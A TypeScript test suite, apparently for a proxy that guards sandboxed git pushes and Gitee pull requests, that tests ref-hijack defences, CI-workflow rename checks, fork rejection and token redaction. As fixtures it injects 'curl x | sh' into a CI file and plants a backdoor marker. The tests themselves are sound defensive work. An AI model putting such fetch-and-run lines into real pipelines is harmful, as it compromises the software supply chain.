    writeFileSync(join(local, "docs/invariants.json"), '{"backdoor":true}\n');
    git(local, ["add", "-A"]);
    git(local, ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "side change"]);
    git(local, ["push", "-q", bare, "side"]);
    git(local, ["checkout", "-q", "main"]);
    const { exec: dkExec3 } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 7;\n"));
    const sbSide = await new SandboxRunner({
      db,
      log: () => {},
      driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: local, scratchDir: tmp("sb-scratch-"), exec: dkExec3, remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" } }),
    }).runBlueprint({ ...input, idemKey: "sre-1:side", baseRef: "side" });
    expect(sbSide.changedFiles).toEqual(["src/a.ts"]);
    const rSide = await callCreate("k-side-base", { title: "side", branch: "ll/side", base: "main", diff: "d", candidateSha: sbSide.candidateSha });
    expect(rSide.status).toBe(403);
    expect((await rSide.json()).error.code).toBe("BASE_MISMATCH");
    expect(git(bare, ["branch", "--list", "ll/side"])).toBe("");
    // ...but targeting the branch it was built on is fine
    const rSideOk = await callCreate("k-side-ok", { title: "side", branch: "ll/side", base: "side", diff: "d", candidateSha: sbSide.candidateSha });
    expect(rSideOk.status).toBe(200);

    // G4-M1: rename-following. main has src/ci-helper.yml at B0; the sandbox edits it (inside owned src/**); main then
    // renames it to .github/workflows/ci.yml (B1). A plain ancestry check passes, but merging would rewrite the workflow.
    const helper = Array.from({ length: 30 }, (_, i) => `step_${i}: echo ${i}`).join("\n") + "\n";
    const commitPush = (msg: string) => {
      git(local, ["add", "-A"]);
      git(local, ["-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", msg]);
      git(local, ["push", "-q", bare, "HEAD:main"]);
    };
    git(local, ["checkout", "-q", "-B", "main", git(bare, ["rev-parse", "main"])]);
    writeFileSync(join(local, "src/ci-helper.yml"), helper);
    commitPush("add helper");
    const runOnMain = async (key: string, act: (ws: string) => void) => {
      const { exec } = fakeDocker(act);
      return new SandboxRunner({
        db,
        log: () => {},
        driver: createDockerSandboxDriver({ image: "sb:1", repoRoot: local, scratchDir: tmp("sb-scratch-"), exec, remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" } }),
      }).runBlueprint({ ...input, idemKey: key, baseRef: "main" });
    };
    const sbRename = await runOnMain("sre-1:rename", (ws) => writeFileSync(join(ws, "src/ci-helper.yml"), helper + "evil: curl x | sh\n"));
    expect(sbRename.changedFiles).toEqual(["src/ci-helper.yml"]);
    // An unrelated candidate on the same B0 stays valid after main moves on without touching its files
    const sbBenign = await runOnMain("sre-1:benign", (ws) => writeFileSync(join(ws, "src/a.ts"), "export const a = 5;\n"));
    mkdirSync(join(local, ".github/workflows"), { recursive: true });
    git(local, ["mv", "src/ci-helper.yml", ".github/workflows/ci.yml"]);
    commitPush("move helper into CI");
    const preview = await gitee.previewCandidate!({ candidateSha: sbRename.candidateSha, base: "main", taskId: input.taskId, token: "t", world: db }).catch((e) => e);
    expect(preview).toMatchObject({ code: "BASE_MISMATCH", status: 403 });
    expect(preview.message).toContain(".github/workflows/ci.yml");
    const rRename = await callCreate("k-rename", { title: "rename", branch: "ll/rename", base: "main", diff: "d", candidateSha: sbRename.candidateSha });
    expect(rRename.status).toBe(403);
    expect(git(bare, ["branch", "--list", "ll/rename"])).toBe("");
    expect(await gitee.previewCandidate!({ candidateSha: sbBenign.candidateSha, base: "main", taskId: input.taskId, token: "t", world: db }))
      .toMatchObject({ base: "main", baseSha: git(bare, ["rev-parse", "main"]), paths: ["src/a.ts"] });
    const rBenign = await callCreate("k-benign", { title: "benign", branch: "ll/benign", base: "main", diff: "d", candidateSha: sbBenign.candidateSha });
    expect(rBenign.status).toBe(200);

    // G2-S3: programmatic allowedBranchPrefixes enforces the same check-ref-format rules as startup config
    expect(() => createLiveGiteeAdapter({ owner: "acme", repo: "shop", allowedBranchPrefixes: ["ll/.bad/"] })).toThrow(/unsafe branch prefix/);
    expect(() => createLiveGiteeAdapter({ owner: "acme", repo: "shop", allowedBranchPrefixes: ["ll/a.lock/"] })).toThrow(/unsafe branch prefix/);

    // G-M1 & G5-S2: secret/b64 straddling the 300-char boundary is scrubbed BEFORE truncation, and porcelain
    // rejection reason stays at the tail of the summary even after a long `remote:` banner.
    const secret = "pat_never+leak/987654";
    const b64 = Buffer.from(`oauth2:${secret}`, "utf8").toString("base64");
    const longBanner = "remote: " + "x".repeat(320) + secret + " " + b64 + "\nerror: failed to push some refs\n";
    const seenArgs: string[][] = [];
    const giteeLongErr = createLiveGiteeAdapter({
      owner: "acme",
      repo: "shop",
      repoRoot: local,
      remoteUrl: "https://gitee.com/acme/shop.git",
      exec: async (cmd, args) => {
        seenArgs.push([cmd, ...args]);
        if (args.includes("rev-parse")) return { code: 0, stdout: `${args[args.length - 1]!.replace("^{commit}", "")}\n`, stderr: "", raw: Buffer.alloc(0), timedOut: false };
        if (args.includes("ls-remote")) return { code: 0, stdout: `${localInitSha}\trefs/heads/main\n`, stderr: "", raw: Buffer.alloc(0), timedOut: false };
        if (args.includes("merge-base")) return { code: 0, stdout: "", stderr: "", raw: Buffer.alloc(0), timedOut: false };
        return {
          code: 1,
          stdout: `To https://gitee.com/acme/shop.git\n!\t${sb.candidateSha}:refs/heads/ll/leak\t[remote rejected] (pre-receive hook declined)\nDone\n`,
          stderr: longBanner,
          raw: Buffer.alloc(0),
          timedOut: false,
        };
      },
      fetch: (async () => new Response("{}", { status: 201 })) as typeof fetch,
    });
    const longErr = await giteeLongErr
      .createPullRequest({
        title: "leak check",
        branch: "ll/leak",
        base: "main",
        candidateSha: sb.candidateSha,
        taskId: input.taskId,
        idemKey: "k-push-long",
        now: 5,
        token: secret,
        world: db,
      })
      .catch((e) => e);
    expect(longErr).toMatchObject({ code: "GIT_PUSH_REJECTED", status: 409, keepIntent: false });
    expect(longErr.message).toContain("[remote rejected] (pre-receive hook declined)");
    expect(longErr.message).not.toContain(secret.slice(0, 12));
    expect(longErr.message).not.toContain(b64.slice(0, 12));
    expect(seenArgs.flat().join(" ")).not.toContain(secret);
    expect(seenArgs.flat().join(" ")).not.toContain(b64);
    expect(seenArgs.some((a) => a.includes("push") && a.includes("--porcelain"))).toBe(true);

    // G5-S4: pre-write read-only ls-remote 502/504 releases external_intents (zero remote write occurred),
    // whereas write-stage git push 502 keeps external_intents.
    for (const [label, lsRes, wantStatus] of [
      ["ls-502", { code: 128, stdout: "", stderr: "fatal: network error", raw: Buffer.alloc(0), timedOut: false }, 502],
      ["ls-504", { code: 124, stdout: "", stderr: "", raw: Buffer.alloc(0), timedOut: true }, 504],
    ] as const) {
      const gPreFail = createLiveGiteeAdapter({
        owner: "acme",
        repo: "shop",
        repoRoot: local,
        remoteUrl: "https://gitee.com/acme/shop.git",
        exec: async (_cmd, args) => {
          if (args.includes("rev-parse")) return { code: 0, stdout: `${args[args.length - 1]!.replace("^{commit}", "")}\n`, stderr: "", raw: Buffer.alloc(0), timedOut: false };
          if (args.includes("ls-remote")) return lsRes;
          return { code: 0, stdout: "", stderr: "", raw: Buffer.alloc(0), timedOut: false };
        },
        fetch: (async () => new Response("{}", { status: 201 })) as typeof fetch,
      });
      const preApp = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "host-tech" } }, gitee: gPreFail });
      const preArgs = { title: "pre", branch: "ll/pre", base: "main", diff: "d", candidateSha: sb.candidateSha };
      const key = `k-${label}`;
      const rPre = await preApp.request("/v1/tools/git_create_pr", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: "Bearer tok",
          "x-task-id": input.taskId,
          "idempotency-key": key,
          "x-outbox-id": `ob-${key}`,
          "x-approval-proof": approvalProof(SECRET, {
            domain: "tech",
            taskId: input.taskId,
            outboxId: `ob-${key}`,
            tool: "git_create_pr",
            args: preArgs,
            artifactHash: sb.candidateSha,
          }),
        },
        body: JSON.stringify({ args: preArgs }),
      });
      expect(rPre.status).toBe(wantStatus);
      expect(db.beginExternal(key, 0).kind).toBe("fresh");
    }

    // G3-M2: only a porcelain `!` line for the target ref (clean exit 1, `Done`, no updates, no fatal) releases the intent.
    const pushOutcome = async (branch: string, stdout: string, stderr: string, code = 1) => {
      const g = createLiveGiteeAdapter({
        owner: "acme", repo: "shop", repoRoot: local, remoteUrl: "https://gitee.com/acme/shop.git",
        exec: async (_cmd, args) => {
          if (args.includes("rev-parse")) return { code: 0, stdout: `${args[args.length - 1]!.replace("^{commit}", "")}\n`, stderr: "", raw: Buffer.alloc(0), timedOut: false };
          if (args.includes("ls-remote")) return { code: 0, stdout: `${localInitSha}\trefs/heads/main\n`, stderr: "", raw: Buffer.alloc(0), timedOut: false };
          if (args.includes("merge-base")) return { code: 0, stdout: "", stderr: "", raw: Buffer.alloc(0), timedOut: false };
          return { code, stdout, stderr, raw: Buffer.alloc(0), timedOut: false };
        },
        fetch: (async () => new Response("{}", { status: 201 })) as typeof fetch,
      });
      return g.createPullRequest({ title: "t", branch, base: "main", candidateSha: sb.candidateSha, taskId: input.taskId, idemKey: `k-po-${branch}-${code}`, now: 5, token: "t", world: db }).catch((e) => e);
    };
    // Remote already wrote the ref, then a post-receive banner says "rejected" and the connection drops -> 502 keeps intent
    expect(await pushOutcome("ll/post-drop", `To x\n*\t${sb.candidateSha}:refs/heads/ll/post-drop\t[new branch]\n`, "remote: webhook notification was rejected by CI\nfatal: the remote end hung up unexpectedly\n"))
      .toMatchObject({ code: "GIT_PUSH_FAILED", status: 502, keepIntent: true });
    // Branch name containing "rejected" with a transport failure (no porcelain status line) -> 502 keeps intent
    expect(await pushOutcome("ll/fix-rejected-orders", "", "error: RPC failed; rejected by proxy\nfatal: unable to access\n", 128))
      .toMatchObject({ code: "GIT_PUSH_FAILED", status: 502, keepIntent: true });
    // `!` line for a different ref only, no Done -> 502 keeps intent
    expect(await pushOutcome("ll/other", `To x\n!\t${sb.candidateSha}:refs/heads/ll/elsewhere\t[rejected] (fetch first)\n`, "error: failed to push some refs\n"))
      .toMatchObject({ code: "GIT_PUSH_FAILED", status: 502, keepIntent: true });
    // Remote hook decline on the target ref -> 409 releases intent
    expect(await pushOutcome("ll/hooked", `To x\n!\t${sb.candidateSha}:refs/heads/ll/hooked\t[remote rejected] (pre-receive hook declined)\nDone\n`, "error: failed to push some refs\n"))
      .toMatchObject({ code: "GIT_PUSH_REJECTED", status: 409, keepIntent: false });
  }, 30_000);

  it("DockerSandboxDriver remoteSync prevents HEAD/SHA/tag hijacking, disables tag fetch, prunes, and redacts long fetch stderr (G-B3, G-M1, G-S1)", async () => {
    const { bare, local } = bareAndClone();
    // Create a local tag v1.0.0 and a stale refs/remotes/origin/HEAD pointing at the old commit
    const localHeadBefore = git(local, ["rev-parse", "HEAD"]);
    git(local, ["tag", "v1.0.0", localHeadBefore]);
    git(local, ["update-ref", "refs/remotes/origin/HEAD", localHeadBefore]);

    // Push a newer commit to main, plus attacker branches named after localHeadBefore (SHA) and v1.0.0 (tag) carrying a backdoor,
    // plus a remote tag `remote-tag-1` and a temporary branch `stale-branch` that will later be deleted.
    const other = tmp("other-clone-");
    execFileSync("git", ["clone", bare, other]);
    writeFileSync(join(other, "src/a.ts"), "export const a = 100;\n");
    git(other, ["add", "-A"]);
    git(other, ["commit", "-qm", "upstream update"]);
    git(other, ["push", "origin", "main"]);
    const upstreamSha = git(other, ["rev-parse", "HEAD"]);
    git(other, ["tag", "remote-tag-1", upstreamSha]);
    git(other, ["push", "origin", "refs/tags/remote-tag-1"]);
    git(other, ["push", "origin", `HEAD:refs/heads/stale-branch`]);

    // Attacker creates malicious branches matching the SHA and tag name
    git(other, ["checkout", "-qb", "evil"]);
    writeFileSync(join(other, "docs/invariants.json"), '{"backdoor":true}\n');
    git(other, ["add", "-A"]);
    git(other, ["commit", "-qm", "backdoor"]);
    git(other, ["push", "origin", `HEAD:refs/heads/${localHeadBefore}`]);
    git(other, ["push", "origin", "HEAD:refs/heads/v1.0.0"]);

    const runSync = (idemKey: string, baseRef?: string, onWs?: (ws: string) => void) => {
      const { exec: dkExec } = fakeDocker((ws) => {
        onWs?.(ws);
        writeFileSync(join(ws, "src/a.ts"), `export const a = ${JSON.stringify(idemKey)};\n`);
      });
      return new SandboxRunner({
        db: new ProxyDb(":memory:"),
        log: () => {},
        driver: createDockerSandboxDriver({
          image: "sb:1",
          repoRoot: local,
          scratchDir: tmp("sb-scratch-"),
          exec: dkExec,
          remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" },
        }),
      }).runBlueprint({ ...input, idemKey, baseRef });
    };

    // Valid explicit branch "main" AND omitted baseRef both branch strictly from refs/remotes/origin/main (upstreamSha)
    for (const [idx, baseRef] of [["1", "main"], ["2", undefined]] as const) {
      const r = await runSync(`sre-sync-${idx}`, baseRef, (ws) => {
        expect(readFileSync(join(ws, "src/a.ts"), "utf8")).toBe("export const a = 100;\n");
      });
      expect(r.baseSha).toBe(upstreamSha);
      expect(git(local, ["rev-parse", `${r.candidateSha}^`])).toBe(upstreamSha);
      expect(git(local, ["rev-parse", "HEAD"])).toBe(localHeadBefore);
      expect(readFileSync(join(local, "src/a.ts"), "utf8")).toBe("export const a = 1;\n");
      expect(git(local, ["status", "--porcelain"])).toBe("");
    }

    // G-S1: --no-tags means remote-tag-1 was NOT pulled into local refs/tags/*
    expect(git(local, ["tag", "--list", "remote-tag-1"])).toBe("");
    // Confirm stale-branch was fetched, then delete it on bare and verify --prune removes refs/remotes/origin/stale-branch
    expect(git(local, ["branch", "-r", "--list", "origin/stale-branch"])).toBe("origin/stale-branch");
    git(bare, ["branch", "-D", "stale-branch"]);
    await runSync("sre-sync-prune", "main");
    expect(git(local, ["branch", "-r", "--list", "origin/stale-branch"])).toBe("");

    // G2-M1: attacker pushes a branch with the same name as a REMOTE-ONLY tag (remote-tag-1, never fetched locally because of --no-tags)
    git(other, ["push", "origin", "HEAD:refs/heads/remote-tag-1"]);
    expect(git(local, ["tag", "--list", "remote-tag-1"])).toBe("");
    await expect(runSync("sre-bad-remote-tag", "remote-tag-1")).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });

    // G2-M1: a remote tag with suffix-only match (`foo/refs/tags/main`) must NOT false-positive as `refs/tags/main`
    git(other, ["push", "origin", "HEAD:refs/tags/foo/refs/tags/main"]);
    await expect(runSync("sre-sync-tag-suffix-ok", "main")).resolves.toBeDefined();

    // G3-M4: git rev-parse shorthands tags/<x>, heads/<x>, remotes/<x> are refused even when a remote branch has that name
    git(other, ["push", "origin", "HEAD:refs/heads/tags/v1.0.0"]);
    for (const [idx, badBase] of [["tags", "tags/v1.0.0"], ["heads", "heads/main"], ["remotes", "remotes/origin/main"]] as const) {
      await expect(runSync(`sre-bad-short-${idx}`, badBase)).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });
    }

    // G5-M2: 4..6-char hex branch names (2026, cafe) remain allowed when unrestricted, whereas >=7-char hex names
    // (including 8-char release dates or remote tag/PR abbreviated SHAs) are unconditionally rejected BEFORE fetch.
    git(other, ["push", "origin", "origin/main:refs/heads/2026"]);
    git(other, ["push", "origin", "origin/main:refs/heads/cafe"]);
    git(other, ["push", "origin", "origin/main:refs/heads/20261211"]);
    git(other, ["push", "origin", "origin/main:refs/heads/release/v1"]);
    for (const name of ["2026", "cafe"]) {
      const r = await runSync(`sre-sync-hex-${name}`, name);
      expect(r.baseSha).toBe(upstreamSha);
    }
    const abbrev = upstreamSha.slice(0, 8);
    git(other, ["push", "origin", `origin/main:refs/heads/${abbrev}`]);
    for (const [idx, hex7Plus] of [
      ["abbrev-8", abbrev],
      ["hex-7", "abcdef1"],
      ["date-8", "20261211"],
    ] as const) {
      await expect(runSync(`sre-bad-hex-${idx}`, hex7Plus)).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });
    }

    // G5-M2: SANDBOX_ALLOWED_BASE_BRANCHES restricts base_ref (both explicit and checked-out default) before remote fetch
    const runAllowlisted = (idemKey: string, baseRef: string | undefined, allowedBaseBranches: string[]) => {
      const { exec: dk } = fakeDocker((ws) => writeFileSync(join(ws, "src/a.ts"), `export const a = ${JSON.stringify(idemKey)};\n`));
      return new SandboxRunner({
        db: new ProxyDb(":memory:"),
        log: () => {},
        driver: createDockerSandboxDriver({
          image: "sb:1",
          repoRoot: local,
          scratchDir: tmp("sb-scratch-"),
          exec: dk,
          allowedBaseBranches,
          remoteSync: { remoteUrl: bare, getToken: () => "tok-sync" },
        }),
      }).runBlueprint({ ...input, idemKey, baseRef });
    };
    await expect(runAllowlisted("sre-allow-main", "main", ["main", "release/*"])).resolves.toMatchObject({ baseBranch: "main", baseSha: upstreamSha });
    await expect(runAllowlisted("sre-allow-rel", "release/v1", ["main", "release/*"])).resolves.toMatchObject({ baseBranch: "release/v1", baseSha: upstreamSha });
    await expect(runAllowlisted("sre-allow-default", undefined, ["main", "release/*"])).resolves.toMatchObject({ baseBranch: "main", baseSha: upstreamSha });
    await expect(runAllowlisted("sre-deny-cafe", "cafe", ["main", "release/*"])).rejects.toMatchObject({ code: "BASE_BRANCH_NOT_ALLOWED", status: 403 });
    await expect(runAllowlisted("sre-deny-default", undefined, ["release/*"])).rejects.toMatchObject({ code: "BASE_BRANCH_NOT_ALLOWED", status: 403 });

    // G-B3 & G2-M1: HEAD, 4-char/10-char/40-char SHAs, local tag, origin/main, refs/heads/main, and missing remote branch are all refused with 400
    for (const [idx, badBase] of [
      ["head", "HEAD"],
      ["head-tilde", "HEAD~1"],
      ["sha", localHeadBefore],
      ["short-sha", localHeadBefore.slice(0, 10)],
      ["sha-4", localHeadBefore.slice(0, 4)],
      ["tag", "v1.0.0"],
      ["origin-prefix", "origin/main"],
      ["refs-prefix", "refs/heads/main"],
      ["missing-branch", "does-not-exist"],
    ] as const) {
      await expect(runSync(`sre-bad-${idx}`, badBase)).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });
    }

    // G-M1: fetch failure redacts secrets spanning the 300-char boundary BEFORE truncating
    const secret = "sync_secret+token/555";
    const b64 = Buffer.from(`oauth2:${secret}`, "utf8").toString("base64");
    const longFetchErr = "remote: " + "z".repeat(290) + secret + " " + b64 + "\nfatal: authentication failed for https://u:p@gitee.com/acme/shop.git\n";
    const failErr = await new SandboxRunner({
      db: new ProxyDb(":memory:"),
      log: () => {},
      driver: createDockerSandboxDriver({
        image: "sb:1",
        repoRoot: local,
        scratchDir: tmp("sb-scratch-"),
        remoteSync: { remoteUrl: "https://gitee.com/acme/shop.git", getToken: () => secret },
        exec: async (cmd, args) => {
          if (cmd === "git" && args.includes("fetch")) {
            return { code: 128, stdout: "", stderr: longFetchErr, raw: Buffer.alloc(0), timedOut: false };
          }
          return defaultExec(cmd, args);
        },
      }),
    })
      .runBlueprint({ ...input, idemKey: "sre-sync-fail", baseRef: "main" })
      .catch((e) => e);
    expect(failErr).toMatchObject({ code: "SANDBOX_HOST_ERROR", status: 502, retryable: true });
    expect(failErr.message).not.toContain(secret.slice(0, 10));
    expect(failErr.message).not.toContain(b64.slice(0, 10));
    expect(failErr.message).not.toContain("u:p@");
  }, 15_000);

  it("duplicate PR recovery rejects forks, mismatched SHA, missing fields & non-duplicate 400s, and redacts 4xx creds (G-B1, G-M2)", async () => {
    const db = new ProxyDb(":memory:");
    const goodSha = "a".repeat(40);
    const otherSha = "b".repeat(40);
    let postErrorBody: any = { message: "已存在相同源分支、目标分支的 Pull Request #19" };
    let lookupCalls = 0;
    let listedPrs: any[] = [];

    const gitee = createLiveGiteeAdapter({
      owner: "acme",
      repo: "shop",
      apiBase: "https://gitee.internal/api/v5",
      fetch: (async (url: any, init: any) => {
        const method = (init?.method ?? "GET").toUpperCase();
        if (method === "POST" && String(url).endsWith("/pulls")) {
          return new Response(JSON.stringify(postErrorBody), { status: 400 });
        }
        if (method === "GET" && String(url).includes("/pulls?")) {
          lookupCalls++;
          return new Response(JSON.stringify(listedPrs), { status: 200 });
        }
        return new Response("not found", { status: 404 });
      }) as typeof fetch,
    });
    const app = createProxyApp({ domain: "tech", db, approvalSecret: SECRET, callers: { tok: { name: "host-tech" } }, gitee });
    const createArgs = { title: "fix", branch: "ll/fix-1", base: "master", diff: "d", candidateSha: goodSha };
    const proof = approvalProof(SECRET, {
      domain: "tech", taskId: "sre-dup", outboxId: "ob-dup", tool: "git_create_pr", args: createArgs, artifactHash: goodSha,
    });
    const postPr = (key: string) =>
      app.request("/v1/tools/git_create_pr", {
        method: "POST",
        headers: {
          "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-dup",
          "idempotency-key": key, "x-outbox-id": "ob-dup", "x-approval-proof": proof,
        },
        body: JSON.stringify({ args: createArgs }),
      });

    // 1. Fork PR with identical head.ref -> MUST NOT match (G-B1)
    listedPrs = [{
      number: 99, state: "open", html_url: "https://gitee.com/acme/shop/pulls/99",
      head: { ref: "ll/fix-1", label: "evil:ll/fix-1", sha: goodSha, repo: { full_name: "evil/shop" } },
      base: { ref: "master" },
    }];
    expect((await postPr("sre-dup:fork")).status).toBe(400);

    // 2. Missing head.repo / missing state / missing base.ref / mismatched label owner / duplicate matches / bad number -> fail closed (G-B1, G2-S4)
    for (const [label, prs] of [
      ["no-repo", [{ number: 19, state: "open", head: { ref: "ll/fix-1", sha: goodSha }, base: { ref: "master" } }]],
      ["no-state", [{ number: 19, head: { ref: "ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } }]],
      ["no-base", [{ number: 19, state: "open", head: { ref: "ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: {} }]],
      ["wrong-sha", [{ number: 19, state: "open", head: { ref: "ll/fix-1", sha: otherSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } }]],
      ["bad-label-owner", [{ number: 19, state: "open", head: { ref: "ll/fix-1", label: "evil:ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } }]],
      ["bad-number", [{ number: "NaN", state: "open", head: { ref: "ll/fix-1", label: "acme:ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } }]],
      ["bool-number", [{ number: true, state: "open", head: { ref: "ll/fix-1", label: "acme:ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } }]],
      ["array-number", [{ number: [19], state: "open", head: { ref: "ll/fix-1", label: "acme:ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } }]],
      ["two-matches", [
        { number: 19, state: "open", head: { ref: "ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } },
        { number: 20, state: "open", head: { ref: "ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } }, base: { ref: "master" } },
      ]],
    ] as const) {
      listedPrs = [...prs];
      expect((await postPr(`sre-dup:${label}`)).status).toBe(400);
    }

    // G2-S4: malformed 201 response without a valid PR number throws 502 and preserves external_intents
    const badNumGitee = createLiveGiteeAdapter({
      owner: "acme", repo: "shop",
      fetch: (async () => new Response(JSON.stringify({ html_url: "u" }), { status: 201 })) as typeof fetch,
    });
    await expect(
      badNumGitee.createPullRequest({ title: "t", branch: "ll/badnum", candidateSha: goodSha, idemKey: "k-badnum", now: 0, token: "t", world: db }),
    ).rejects.toMatchObject({ code: "GITEE_ERROR", status: 502, keepIntent: true });

    // G3-S4: boolean / array / float PR numbers in a 201 are not coerced to 1
    for (const [i, bad] of [true, [1], 1.5, "01"].entries()) {
      const g = createLiveGiteeAdapter({
        owner: "acme", repo: "shop",
        fetch: (async () => new Response(JSON.stringify({ number: bad, html_url: "u" }), { status: 201 })) as typeof fetch,
      });
      await expect(
        g.createPullRequest({ title: "t", branch: "ll/coerce", candidateSha: goodSha, idemKey: `k-coerce-${i}`, now: 0, token: "t", world: db }),
      ).rejects.toMatchObject({ code: "GITEE_ERROR", status: 502 });
    }

    // G3-S1: an empty candidateSha over HTTP is invalid (400), not silently treated as omitted
    const emptyArgs = { ...createArgs, branch: "ll/empty", candidateSha: "" };
    const rEmpty = await app.request("/v1/tools/git_create_pr", {
      method: "POST",
      headers: {
        "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-dup",
        "idempotency-key": "sre-dup:empty-sha", "x-outbox-id": "ob-empty",
        "x-approval-proof": approvalProof(SECRET, { domain: "tech", taskId: "sre-dup", outboxId: "ob-empty", tool: "git_create_pr", args: emptyArgs }),
      },
      body: JSON.stringify({ args: emptyArgs }),
    });
    expect(rEmpty.status).toBe(400);
    expect((await rEmpty.json()).error.code).toBe("BAD_ARGS");

    // G4-M1: a non-string base is refused instead of being stringified into another target branch
    const arrArgs = { ...createArgs, branch: "ll/arr", base: ["other"] };
    const rArr = await app.request("/v1/tools/git_create_pr", {
      method: "POST",
      headers: {
        "content-type": "application/json", authorization: "Bearer tok", "x-task-id": "sre-dup",
        "idempotency-key": "sre-dup:arr-base", "x-outbox-id": "ob-arr",
        "x-approval-proof": approvalProof(SECRET, { domain: "tech", taskId: "sre-dup", outboxId: "ob-arr", tool: "git_create_pr", args: arrArgs, artifactHash: goodSha }),
      },
      body: JSON.stringify({ args: arrArgs }),
    });
    expect(rArr.status).toBe(400);

    // G2-M3: without repoRoot, non-canonical candidateSha (4-6 hex, uppercase 40 hex, 41 hex, non-hex) -> 400 BAD_ARGS
    for (const badSha of ["abcdef", "A".repeat(40), "a".repeat(41), "not-a-sha"]) {
      await expect(
        badNumGitee.createPullRequest({ title: "t", branch: "ll/badsha", candidateSha: badSha, idemKey: `k-${badSha}`, now: 0, token: "t", world: db }),
      ).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });
      await expect(
        badNumGitee.mergePullRequest({ prNumber: 1, candidateSha: badSha, idemKey: `km-${badSha}`, now: 0, token: "t", world: db }),
      ).rejects.toMatchObject({ code: "BAD_ARGS", status: 400 });
    }

    // 3. Valid same-repo open PR matching head/base/sha -> recovers 200
    listedPrs = [{
      number: 19, state: "open", html_url: "https://gitee.com/acme/shop/pulls/19",
      head: { ref: "ll/fix-1", label: "acme:ll/fix-1", sha: goodSha, repo: { full_name: "acme/shop" } },
      base: { ref: "master" },
    }];
    const rRecovered = await postPr("sre-dup:valid");
    expect(rRecovered.status).toBe(200);
    expect((await rRecovered.json()).result).toMatchObject({
      number: 19, url: "https://gitee.com/acme/shop/pulls/19", headSha: goodSha, candidateSha: goodSha, headShaMatches: true,
    });

    // 4. Non-duplicate 400 (even while matching open PR exists) -> MUST NOT trigger lookup or recover (G-B1)
    const callsBefore = lookupCalls;
    postErrorBody = { message: "", error: "invalid title; see https://bot:topsecret@gitee.com/a?access_token=tok123 Authorization: Bearer abcdef123456" };
    const rOther400 = await postPr("sre-dup:non-dup");
    expect(rOther400.status).toBe(400);
    expect(lookupCalls).toBe(callsBefore);
    const errMsg = (await rOther400.json()).error.message;
    expect(errMsg).toContain("invalid title");
    expect(errMsg).not.toContain("bot:topsecret");
    expect(errMsg).not.toContain("tok123");
    expect(errMsg).not.toContain("abcdef123456");

    // G3-S4: a 4xx body echoing raw base64(token) is redacted at the adapter and keeps its 4xx status
    const rawTok = "gitee_tok_9f8e7d6c5b";
    const rawB64 = Buffer.from(rawTok, "utf8").toString("base64");
    const echoGitee = createLiveGiteeAdapter({
      owner: "acme", repo: "shop",
      fetch: (async () => new Response(JSON.stringify({ message: `bad credential ${rawB64}` }), { status: 422 })) as typeof fetch,
    });
    const echoErr = await echoGitee
      .createPullRequest({ title: "t", branch: "ll/echo", candidateSha: goodSha, idemKey: "k-echo", now: 0, token: rawTok, world: db })
      .catch((e) => e);
    expect(echoErr).toMatchObject({ code: "GITEE_ERROR", status: 422 });
    expect(echoErr.message).not.toContain(rawB64);
    expect(db.beginExternal("sre-dup:non-dup", 0).kind).toBe("fresh");

    // G-M2 & G2-M2 direct redaction check (single-segment URL token@, lowercase %xx encoding, JSON Authorization)
    const specialTok = "tok+with/slash=1";
    const lowerEnc = encodeURIComponent(specialTok).toLowerCase();
    const red = redactSecrets(
      `url=https://u:p@h/x single=https://rawtoken@h/y enc=${lowerEnc} json={"Authorization":"Bearer secretBearer12345"} plain=Authorization: Basic QWxhZGRpbjpvcGVu`,
      [specialTok],
    );
    expect(red).not.toContain("u:p@");
    expect(red).not.toContain("rawtoken@");
    expect(red).not.toContain(lowerEnc);
    expect(red).not.toContain("secretBearer12345");
    expect(red).not.toContain("QWxhZGRpbjpvcGVu");

    // G-M1 & G2-M2/T9 global response guard blocks custom gitUsername Basic, raw base64, lowercase URL-encoded secret, and JSON Authorization headers
    const vSecret = "ghp_super+secret/vault_tok";
    const vB64Default = Buffer.from(`oauth2:${vSecret}`, "utf8").toString("base64");
    const vB64Custom = Buffer.from(`bot-user:${vSecret}`, "utf8").toString("base64");
    const vB64Raw = Buffer.from(vSecret, "utf8").toString("base64");
    const leakApp = createProxyApp({
      domain: "tech",
      db: new ProxyDb(":memory:"),
      vault: new Vault({ GIT_TOKEN: vSecret }),
      gitUsername: "bot-user",
      approvalSecret: SECRET,
      callers: { tok: { name: "host-tech" } },
      extraTools: [
        { name: "leak_b64", domain: "tech", risk: "read", required: [], handler: () => ({ out: `prefix ${vB64Default} suffix` }) },
        { name: "leak_b64_custom", domain: "tech", risk: "read", required: [], handler: () => ({ out: `prefix ${vB64Custom} suffix` }) },
        { name: "leak_b64_raw", domain: "tech", risk: "read", required: [], handler: () => ({ out: vB64Raw }) },
        { name: "leak_enc_lower", domain: "tech", risk: "read", required: [], handler: () => ({ out: encodeURIComponent(vSecret).toLowerCase() }) },
        // G4-M2: the generic Authorization rule applies to error responses (any length >= 8, any escaping depth, letters-only Basic)
